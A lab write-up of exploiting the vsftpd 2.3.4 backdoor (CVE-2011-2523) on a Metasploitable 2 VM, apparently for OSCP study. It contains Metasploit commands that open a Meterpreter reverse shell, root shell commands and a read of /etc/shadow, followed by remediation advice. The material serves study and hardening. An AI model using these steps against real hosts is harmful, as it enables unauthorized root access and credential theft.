# Metasploitable 2 Lab — `vsftpd 2.3.4` (`CVE-2011-2523`) Analysis & Post-Exploitation

**Environment:** Isolated Local VirtualBox Host-Only Lab  
- **Attacker (Kali Linux):** `192.168.56.101`
- **Target (Metasploitable 2):** `192.168.56.102`
- **Service:** `21/tcp` — `vsFTPd 2.3.4` (`CVE-2011-2523`)
- **Framework:** Metasploit Framework `v6.4.135-dev`
- **Date:** 2026-12-23

> **Disclaimer:** Performed strictly on an isolated, locally owned Metasploitable 2 lab VM for OSCP preparation and defensive study.

---

## 1. Objective
Verify the `vsFTPd 2.3.4` backdoor condition on a local Metasploitable 2 lab machine, document the Metasploit `v6.4` payload workflow (including common troubleshooting pitfalls), confirm `root` access, inspect legacy `/etc/shadow` hashing posture, and document remediation steps.

---

## 2. Vulnerability Summary (`CVE-2011-2523`)
In 2011, a malicious backdoor was injected into the distributed `vsftpd-2.3.4` source archive. When an FTP username containing `:)` (smiley) is sent to port `21/tcp`, the daemon spawns a root shell listener on port `6200/tcp` without authentication.

---

## 3. Lab Steps & Observed Output

### 3.1 Metasploit Module Setup
In Metasploit `v6.4.135-dev`, `exploit/unix/ftp/vsftpd_234_backdoor` defaults to `cmd/linux/http/x86/meterpreter_reverse_tcp`, which requires **`LHOST`** (singular — not `LHOSTS`):

```text
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
set LHOST 192.168.56.101
exploit
```

- First run hit a cooldown/stale state (`Unable to connect to backdoor on 6200/TCP. Cooldown?`).
- After resetting the lab VM, the backdoor spawned cleanly and opened Meterpreter Session 1:
  ```text
  [*] 192.168.56.102:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
  [+] 192.168.56.102:21 - Backdoor has been spawned!
  [*] Meterpreter session 1 opened (192.168.56.101:4444 -> 192.168.56.102:39256)
  ```

![Meterpreter Session Opened](./images/metasploitable2-vsftpd/01-meterpreter-session.jpg)

---

### 3.2 Confirming `root` Shell Access
`whoami` is an OS command rather than a built-in Meterpreter command (use `getuid` at the `meterpreter >` prompt, or drop to a system shell first):

```text
meterpreter > shell
Process 4650 created.
Channel 1 created.
whoami
root
pwd
/
ls -la
```

- Kernel confirmed via symlink: `initrd.img -> boot/initrd.img-2.6.24-16-server`.
- Note for cleanup: payload-dropped binaries (e.g., random-named executables in `/`) should be documented and removed after testing on authorized engagements.

![Root Shell Verification](./images/metasploitable2-vsftpd/02-root-shell-verify.jpg)

---

### 3.3 Reviewing `/etc/shadow` Hash Posture (Redacted)
Inspecting `/etc/shadow` confirmed multiple local lab accounts using the legacy **`$1$`** prefix (**MD5crypt**):

```text
klog:$1$<REDACTED>:14742:0:99999:7:::
msfadmin:$1$<REDACTED>:14684:0:99999:7:::
postgres:$1$<REDACTED>:14685:0:99999:7:::
user:$1$<REDACTED>:14699:0:99999:7:::
service:$1$<REDACTED>:14715:0:99999:7:::
test:$1$<REDACTED>:17935:0:99999:7:::
```

![Etc Shadow Lab Inspection](./images/metasploitable2-vsftpd/03-etc-shadow-hashes.jpg)

---

## 4. Lessons Learned (Troubleshooting Notes)
1. **`LHOST` vs `RHOSTS`:** `RHOSTS` is plural (multiple targets), `LHOST` is singular (one attacker interface).
2. **Metasploit `v6.4` Default Payload:** Unlike older tutorials using `cmd/unix/interact`, `v6.4` uses a `reverse_tcp` payload by default — so `LHOST` is mandatory.
3. **`meterpreter > whoami` fails:** Use `getuid` inside Meterpreter, or run `shell` first to execute Linux commands like `whoami`.
4. **Weak Hashing Detection:** `$1$` in `/etc/shadow` indicates outdated MD5crypt hashes, which are significantly weaker against modern offline cracking than `$6$` (SHA-512) or `$y$` (yescrypt).

---

## 5. Remediation (How to Fix / Harden)
- **Upgrade `vsftpd` Immediately:** Replace `vsftpd 2.3.4` with a verified, current package from official OS repositories and validate checksums/signatures.
- **Disable Legacy Plaintext FTP:** Turn off `21/tcp` and switch file transfers to **SFTP (SSH `22/tcp`)** or **FTPS**.
- **Modernize Password Hashing:** Migrate away from MD5crypt (`$1$`) to **yescrypt (`$y$`)** or **SHA-512 (`$6$`)** via PAM configuration.
- **Retire End-of-Life OS & Segment Network:** Upgrade off Linux `2.6.24` (Ubuntu 8.04 EOL) and restrict management/file-transfer services with host firewall rules.
